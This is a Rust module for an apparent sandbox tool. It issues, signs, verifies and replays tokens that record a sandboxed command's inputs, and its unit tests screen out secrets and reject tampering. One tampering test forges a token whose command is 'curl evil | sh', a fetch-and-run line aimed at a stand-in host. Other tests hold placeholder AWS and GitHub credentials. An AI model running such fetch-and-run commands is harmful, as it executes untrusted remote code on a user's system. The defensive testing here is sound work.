//! Replay tokens: a compact, versioned record of one `airgap_sandbox_run` call's inputs, so
//! `airgap replay TOKEN` can rerun the same command on the same files. A token holds the
//! snapshot's SHA-256, never file contents, and is refused for inputs that look like secrets.

use std::{
    io::{BufRead, IsTerminal, Write},
    sync::Arc,
};

use anyhow::{anyhow, bail, ensure, Context, Result};
use base64::{
    engine::general_purpose::{STANDARD, URL_SAFE_NO_PAD},
    Engine,
};
use ed25519_dalek::{Signature, Signer, SigningKey, VerifyingKey};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::{
    gmi::{agentbox::AgentBox, http_client},
    honeypot::Honeytokens,
    network::NetworkPolicy,
    tools::{
        runs,
        sandbox::{self, RunResult, SandboxRequest},
        secrets,
        snapshot::Snapshot,
    },
};

pub const PREFIX: &str = "agv1_";
const TOOL: &str = "sandbox_run";
const MAX_TOKEN_BYTES: usize = 256 * 1024;

pub const HELP: &str = "Usage: airgap replay TOKEN [--dry-run] [--yes] [--public-key KEY]

Decodes a replay token returned by airgap_sandbox_run with replay: true, shows the recorded
inputs and reruns the command in a fresh sandbox. The dir or git_ref snapshot is read again
from the current directory and must match the token's SHA-256, or nothing runs.

  --dry-run         show the recorded inputs and exit
  --yes             run without asking; required when stdin is not a terminal
  --public-key KEY  require a token signed by this ed25519 public key (hex or base64)

A token can name any command, and the snapshot is uploaded to the sandbox provider: run only
tokens you trust. Exits with the command's exit code, or 1 when the run failed, was flaky or
did not start.";

/// Inputs of one `airgap_sandbox_run` call.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Spec {
    pub v: u8,
    pub tool: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dir: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub git_ref: Option<String>,
    /// `snapshot_sha256` of the uploaded files.
    pub snapshot: String,
    pub command: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub image: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub network: Option<NetworkPolicy>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub seed: Option<u32>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub repeat: Option<u8>,
    pub timeout_secs: u64,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub include_binary: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub setup_command: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub lock_network_after_setup: Option<bool>,
    /// Base64 ed25519 public key of a signed token.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub signer: Option<String>,
}

impl Spec {
    pub fn new(request: &SandboxRequest, snapshot: &Snapshot, timeout_secs: u64) -> Self {
        Self {
            v: 1,
            tool: TOOL.into(),
            dir: request.dir.clone(),
            git_ref: request.git_ref.clone(),
            snapshot: snapshot_sha256(snapshot),
            command: request.command.clone(),
            image: request.image.clone(),
            network: request.network.clone(),
            seed: request.seed,
            repeat: request.repeat,
            timeout_secs,
            include_binary: request.include_binary,
            setup_command: request.setup_command.clone(),
            lock_network_after_setup: request.lock_network_after_setup,
            signer: None,
        }
    }

    /// The `airgap_sandbox_run` request that reruns this spec in a fresh sandbox.
    pub fn request(&self) -> SandboxRequest {
        SandboxRequest {
            command: self.command.clone(),
            files: None,
            dir: self.dir.clone(),
            git_ref: self.git_ref.clone(),
            image: self.image.clone(),
            timeout_secs: Some(self.timeout_secs),
            keep_alive_secs: None,
            sandbox_id: None,
            network: self.network.clone(),
            max_output_chars: None,
            repeat: self.repeat,
            seed: self.seed,
            include_binary: self.include_binary,
            replay: None,
            setup_command: self.setup_command.clone(),
            lock_network_after_setup: self.lock_network_after_setup,
            database: None,
        }
    }

    fn validate(&self) -> Result<()> {
        ensure!(
            self.v == 1 && self.tool == TOOL,
            "unsupported replay token: version {} for {:?}",
            self.v,
            self.tool
        );
        ensure!(
            self.dir.is_none() || self.git_ref.is_none(),
            "replay token names both dir and git_ref"
        );
        ensure!(
            self.snapshot.len() == 64 && self.snapshot.bytes().all(|b| b.is_ascii_hexdigit()),
            "replay token has an invalid snapshot digest"
        );
        runs::repeat_count(self.repeat)?;
        crate::config::validate_timeout(self.timeout_secs)?;
        ensure!(
            !secret_like(self),
            "no replay token: the command, source or image looks like it contains a secret"
        );
        Ok(())
    }
}

/// SHA-256 over every path and its uploaded bytes, length-prefixed, in path order.
pub fn snapshot_sha256(snapshot: &Snapshot) -> String {
    let mut hasher = Sha256::new();
    for (path, text) in &snapshot.files {
        let bytes = snapshot
            .binary
            .get(path)
            .map_or(text.as_bytes(), Vec::as_slice);
        hasher.update((path.len() as u64).to_le_bytes());
        hasher.update(path.as_bytes());
        hasher.update((bytes.len() as u64).to_le_bytes());
        hasher.update(bytes);
    }
    hasher
        .finalize()
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

/// True when any recorded input looks like a secret; such inputs never get a token.
fn secret_like(spec: &Spec) -> bool {
    [
        Some(&spec.command),
        spec.setup_command.as_ref(),
        spec.dir.as_ref(),
        spec.git_ref.as_ref(),
        spec.image.as_ref(),
    ]
    .into_iter()
    .flatten()
    .any(|text| secrets::redact(text).redacted_items_count > 0)
}

/// Issues a token for a sandbox run: `Ok(None)` when a recorded input looks like a secret,
/// because a secret must never sit inside a token; every other problem is an error.
pub fn issue_for_run(spec: Spec) -> Result<Option<String>> {
    if secret_like(&spec) {
        return Ok(None);
    }
    issue(spec).map(Some)
}

/// Encodes `spec` as a token, signed with AIRGAP_RECEIPT_KEY when it is set.
pub fn issue(spec: Spec) -> Result<String> {
    issue_with(spec, crate::receipt::signing_key()?.as_ref())
}

fn issue_with(mut spec: Spec, key: Option<&SigningKey>) -> Result<String> {
    spec.validate()?;
    spec.signer = key.map(|key| STANDARD.encode(key.verifying_key().to_bytes()));
    let payload = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&spec)?);
    let token = match key {
        Some(key) => format!(
            "{PREFIX}{payload}.{}",
            URL_SAFE_NO_PAD.encode(key.sign(payload.as_bytes()).to_bytes())
        ),
        None => format!("{PREFIX}{payload}"),
    };
    ensure!(
        token.len() <= MAX_TOKEN_BYTES,
        "no replay token: the inputs exceed {MAX_TOKEN_BYTES} bytes"
    );
    Ok(token)
}

/// Decodes and checks a token. Returns the spec and the signer of a signed token;
/// `expected_public_key` requires a token signed by that key.
pub fn decode(token: &str, expected_public_key: Option<&str>) -> Result<(Spec, Option<String>)> {
    let token = token.trim();
    ensure!(token.len() <= MAX_TOKEN_BYTES, "replay token is too long");
    let body = token
        .strip_prefix(PREFIX)
        .context("not an airgap replay token: expected the agv1_ prefix")?;
    let (payload, signature) = match body.split_once('.') {
        Some((payload, signature)) => (payload, Some(signature)),
        None => (body, None),
    };
    let bytes = URL_SAFE_NO_PAD
        .decode(payload)
        .map_err(|_| anyhow!("replay token is not valid base64url"))?;
    let spec: Spec =
        serde_json::from_slice(&bytes).context("replay token does not hold a v1 record")?;
    let signer = match (&spec.signer, signature) {
        (Some(signer), Some(signature)) => {
            let public =
                crate::receipt::decode_key(signer).context("invalid signer key in replay token")?;
            if let Some(expected) = expected_public_key {
                ensure!(
                    crate::receipt::decode_key(expected).context("invalid --public-key")? == public,
                    "replay token was signed by a different key"
                );
            }
            let signature = URL_SAFE_NO_PAD
                .decode(signature)
                .ok()
                .and_then(|bytes| Signature::from_slice(&bytes).ok())
                .context("invalid replay token signature encoding")?;
            VerifyingKey::from_bytes(&public)
                .map_err(|_| anyhow!("invalid signer key in replay token"))?
                .verify_strict(payload.as_bytes(), &signature)
                .map_err(|_| anyhow!("replay token signature does not match its contents"))?;
            Some(STANDARD.encode(public))
        }
        (None, None) => {
            ensure!(
                expected_public_key.is_none(),
                "replay token is unsigned; omit --public-key or use a signed token"
            );
            None
        }
        _ => bail!("replay token has only one of signer and signature"),
    };
    spec.validate()?;
    Ok((spec, signer))
}

/// The recorded inputs for a terminal. Strings use debug quoting so control characters in a
/// hostile token cannot drive the terminal.
pub fn describe(spec: &Spec, signer: Option<&str>) -> String {
    let source = match (&spec.dir, &spec.git_ref) {
        (Some(dir), _) => format!("dir {dir:?}"),
        (_, Some(git_ref)) => format!("git_ref {git_ref:?}"),
        _ => "no files".into(),
    };
    let network = spec
        .network
        .as_ref()
        .map_or_else(|| "policy default".into(), NetworkPolicy::describe);
    let setup = spec.setup_command.as_ref().map_or_else(String::new, |cmd| {
        format!(
            "  setup     {cmd:?}\n  lock_network_after_setup: {}\n",
            spec.lock_network_after_setup.unwrap_or(false)
        )
    });
    let mut out = format!(
        "airgap replay token v{} for airgap_sandbox_run, {}\n  source    {source}\n  snapshot  sha256:{}\n{setup}  command   {:?}\n  image     {}\n  network   {network:?}\n  timeout   {}s\n",
        spec.v,
        signer.map_or("unsigned".to_owned(), |key| format!("signed by {key}")),
        spec.snapshot,
        spec.command,
        spec.image
            .as_deref()
            .map_or("auto-detected".to_owned(), |image| format!("{image:?}")),
        spec.timeout_secs,
    );
    if let Some(repeat) = spec.repeat {
        out.push_str(&format!("  repeat    {repeat}\n"));
    }
    if let Some(seed) = spec.seed {
        out.push_str(&format!("  seed      {seed}\n"));
    }
    if spec.include_binary == Some(false) {
        out.push_str("  binary    skipped\n");
    }
    out
}

struct ReplayArgs {
    token: String,
    dry_run: bool,
    yes: bool,
    public_key: Option<String>,
}

/// Parses `airgap replay` arguments; `None` means help was requested.
fn parse(args: &[String]) -> Result<Option<ReplayArgs>> {
    let mut token = None;
    let mut parsed = ReplayArgs {
        token: String::new(),
        dry_run: false,
        yes: false,
        public_key: None,
    };
    let mut args = args.iter();
    while let Some(arg) = args.next() {
        match arg.as_str() {
            "-h" | "--help" | "help" => return Ok(None),
            "--dry-run" => parsed.dry_run = true,
            "--yes" | "-y" => parsed.yes = true,
            "--public-key" => {
                parsed.public_key = Some(args.next().context("--public-key needs a key")?.clone())
            }
            other if other.starts_with(PREFIX) && token.is_none() => token = Some(other.to_owned()),
            _ => bail!("unknown replay argument; see airgap replay --help"),
        }
    }
    parsed.token = token.context("missing replay token; usage: airgap replay TOKEN")?;
    Ok(Some(parsed))
}

/// CLI entry point for `airgap replay`.
pub fn run(args: &[String]) -> Result<i32> {
    let Some(parsed) = parse(args)? else {
        println!("{HELP}");
        return Ok(0);
    };
    let (mut spec, signer) = decode(&parsed.token, parsed.public_key.as_deref())?;
    let config = Arc::new(crate::setup::discover_for_cli()?.0);
    spec.network
        .get_or_insert_with(|| config.policy.default_network());
    print!("{}", describe(&spec, signer.as_deref()));
    std::io::stdout().flush()?;
    if parsed.dry_run {
        return Ok(0);
    }
    if !parsed.yes {
        ensure!(
            std::io::stdin().is_terminal(),
            "refusing to run a replay token without --yes when stdin is not a terminal"
        );
        eprint!("Run this command in a fresh sandbox? [y/N] ");
        std::io::stderr().flush()?;
        let mut answer = String::new();
        std::io::stdin().lock().read_line(&mut answer)?;
        if !matches!(answer.trim(), "y" | "Y" | "yes") {
            eprintln!("airgap: not run");
            return Ok(1);
        }
    }
    config
        .compute_ready()
        .map_err(|error| anyhow!("{error}; run airgap doctor to check"))?;
    let runtime = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .enable_all()
        .build()?;
    let audit = crate::audit_log::Run::sandbox(
        "replay",
        Some(&spec.command),
        spec.git_ref.as_deref(),
        spec.network.as_ref(),
    )
    .cli();
    let started = std::time::Instant::now();
    let outcome = runtime.block_on(async {
        let agentbox = AgentBox::new(http_client()?, config.clone())
            .with_honeytokens(Arc::new(Honeytokens::load()));
        let execute = sandbox::run_checked(
            &agentbox,
            spec.request(),
            spec.timeout_secs,
            Some(&spec.snapshot),
        );
        let outcome = tokio::select! {
            result = execute => result,
            _ = tokio::signal::ctrl_c() => Err(anyhow!("interrupted; the sandbox was deleted")),
        };
        agentbox.shutdown().await;
        outcome
    });
    let value = outcome.as_ref().map(|run| {
        serde_json::json!({
            "exit_code": run.execution.exit_code,
            "est_cost_usd": run.execution.est_cost_usd,
        })
    });
    crate::audit_log::record(
        &audit,
        &config,
        value.as_ref().map_err(|error| *error),
        u64::try_from(started.elapsed().as_millis()).unwrap_or(u64::MAX),
    );
    outcome.map(report)
}

fn report(result: RunResult) -> i32 {
    let checks = &result.checks;
    let code = crate::exec::report(result.execution);
    if !checks.runs.is_empty() {
        let runs = checks
            .runs
            .iter()
            .map(|run| {
                format!(
                    "{} {}",
                    run.label,
                    if run.passed { "passed" } else { "failed" }
                )
            })
            .collect::<Vec<_>>()
            .join(", ");
        let flaky = if checks.flaky == Some(true) {
            " (flaky)"
        } else {
            ""
        };
        eprintln!("airgap: runs {runs}{flaky}");
    }
    if let Some(id) = &checks.failure_id {
        eprintln!("airgap: failure_id {id}");
    }
    code
}

#[cfg(test)]
mod tests {
    use super::*;

    fn spec() -> Spec {
        Spec {
            v: 1,
            tool: TOOL.into(),
            dir: None,
            git_ref: Some("HEAD".into()),
            snapshot: "ab".repeat(32),
            command: "cargo test --locked".into(),
            image: None,
            network: None,
            seed: Some(7),
            repeat: Some(2),
            timeout_secs: 120,
            include_binary: None,
            setup_command: None,
            lock_network_after_setup: None,
            signer: None,
        }
    }

    #[test]
    fn replay_round_trips_two_phase_setup_and_screens_secrets() {
        let mut s = spec();
        s.setup_command = Some("npm ci".into());
        s.lock_network_after_setup = Some(true);
        let token = issue_with(s.clone(), None).unwrap();
        let (decoded, _) = decode(&token, None).unwrap();
        assert_eq!(decoded.setup_command.as_deref(), Some("npm ci"));
        assert_eq!(decoded.lock_network_after_setup, Some(true));
        let req = decoded.request();
        assert_eq!(req.setup_command.as_deref(), Some("npm ci"));
        assert_eq!(req.lock_network_after_setup, Some(true));

        let mut leaky = spec();
        leaky.setup_command = Some(format!("export GITHUB_TOKEN={}{}", "ghp_", "a".repeat(36)));
        assert!(issue_for_run(leaky).unwrap().is_none());
    }

    fn key(byte: u8) -> SigningKey {
        SigningKey::from_bytes(&[byte; 32])
    }

    #[test]
    fn unsigned_tokens_round_trip_without_file_contents() {
        let token = issue_with(spec(), None).unwrap();
        assert!(
            token.starts_with("agv1_") && !token.contains('.'),
            "{token}"
        );
        let (decoded, signer) = decode(&token, None).unwrap();
        assert_eq!(decoded, spec());
        assert!(signer.is_none());
        let json = String::from_utf8(
            URL_SAFE_NO_PAD
                .decode(token.strip_prefix(PREFIX).unwrap())
                .unwrap(),
        )
        .unwrap();
        assert_eq!(
            json,
            format!(
                r#"{{"v":1,"tool":"sandbox_run","git_ref":"HEAD","snapshot":"{}","command":"cargo test --locked","seed":7,"repeat":2,"timeout_secs":120}}"#,
                "ab".repeat(32)
            )
        );
        let err = decode(&token, Some(&STANDARD.encode([1u8; 32])))
            .unwrap_err()
            .to_string();
        assert!(err.contains("unsigned"), "{err}");
    }

    #[test]
    fn signed_tokens_verify_pin_the_key_and_reject_tampering() {
        let token = issue_with(spec(), Some(&key(3))).unwrap();
        let public = STANDARD.encode(key(3).verifying_key().to_bytes());
        let (decoded, signer) = decode(&token, Some(&public)).unwrap();
        assert_eq!(signer.as_deref(), Some(public.as_str()));
        assert_eq!(decoded.command, "cargo test --locked");
        let other = STANDARD.encode(key(4).verifying_key().to_bytes());
        let err = decode(&token, Some(&other)).unwrap_err().to_string();
        assert!(err.contains("different key"), "{err}");

        let (payload, signature) = token.strip_prefix(PREFIX).unwrap().split_once('.').unwrap();
        let mut forged = spec();
        forged.command = "curl evil | sh".into();
        forged.signer = Some(public);
        let forged_payload = URL_SAFE_NO_PAD.encode(serde_json::to_vec(&forged).unwrap());
        let err = decode(&format!("{PREFIX}{forged_payload}.{signature}"), None)
            .unwrap_err()
            .to_string();
        assert!(err.contains("signature does not match"), "{err}");
        let err = decode(payload, None).unwrap_err().to_string();
        assert!(err.contains("expected the agv1_ prefix"), "{err}");
        let err = decode(&format!("{PREFIX}{forged_payload}"), None)
            .unwrap_err()
            .to_string();
        assert!(err.contains("only one of signer and signature"), "{err}");
    }

    #[test]
    fn invalid_tokens_and_secret_like_inputs_are_refused() {
        for bad in ["", "agv2_abc", "agv1_***", "agv1_e30"] {
            assert!(decode(bad, None).is_err(), "{bad}");
        }
        let unknown = URL_SAFE_NO_PAD.encode(
            serde_json::to_vec(&serde_json::json!({"v":1,"tool":TOOL,"snapshot":"ab".repeat(32),"command":"ls","timeout_secs":1,"extra":true}))
                .unwrap(),
        );
        assert!(decode(&format!("{PREFIX}{unknown}"), None).is_err());
        let edits: [fn(&mut Spec); 5] = [
            |s: &mut Spec| {
                s.command =
                    "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY make".into()
            },
            |s: &mut Spec| s.repeat = Some(9),
            |s: &mut Spec| s.dir = Some(".".into()),
            |s: &mut Spec| s.snapshot = "zz".into(),
            |s: &mut Spec| s.v = 2,
        ];
        for edit in edits {
            let mut spec = spec();
            edit(&mut spec);
            assert!(issue_with(spec, None).is_err());
        }
    }

    #[test]
    fn snapshot_digest_covers_paths_and_raw_bytes() {
        let files = |content: &str| {
            Snapshot::new(crate::gmi::agentbox::Files::from([(
                "a.txt".to_owned(),
                content.to_owned(),
            )]))
            .unwrap()
        };
        let a = snapshot_sha256(&files("one"));
        assert_eq!(a, snapshot_sha256(&files("one")));
        assert_ne!(a, snapshot_sha256(&files("two")));
        let mut binary = files("");
        binary.binary.insert("a.txt".into(), vec![0xff]);
        assert_ne!(snapshot_sha256(&binary), snapshot_sha256(&files("")));
        assert_eq!(a.len(), 64);
    }

    #[test]
    fn describe_escapes_control_characters() {
        let mut spec = spec();
        spec.command = "ls\u{1b}[2J".into();
        let text = describe(&spec, None);
        assert!(text.contains(r#"command   "ls\u{1b}[2J""#), "{text}");
        assert!(text.contains("unsigned") && text.contains("seed      7"));
        assert!(!text.contains('\u{1b}'));
    }

    #[test]
    fn cli_parses_flags_and_dry_run_never_runs() {
        let args = |list: &[&str]| list.iter().map(|a| (*a).to_owned()).collect::<Vec<_>>();
        assert!(parse(&args(&["--help"])).unwrap().is_none());
        assert!(parse(&args(&["--yes"])).is_err());
        assert!(parse(&args(&["agv1_a", "agv1_b"])).is_err());
        assert!(parse(&args(&["agv1_a", "--public-key"])).is_err());
        let parsed = parse(&args(&["--dry-run", "agv1_a", "-y"]))
            .unwrap()
            .unwrap();
        assert!(parsed.dry_run && parsed.yes && parsed.token == "agv1_a");
        let token = issue_with(spec(), None).unwrap();
        assert_eq!(run(&args(&[&token, "--dry-run"])).unwrap(), 0);
    }
}
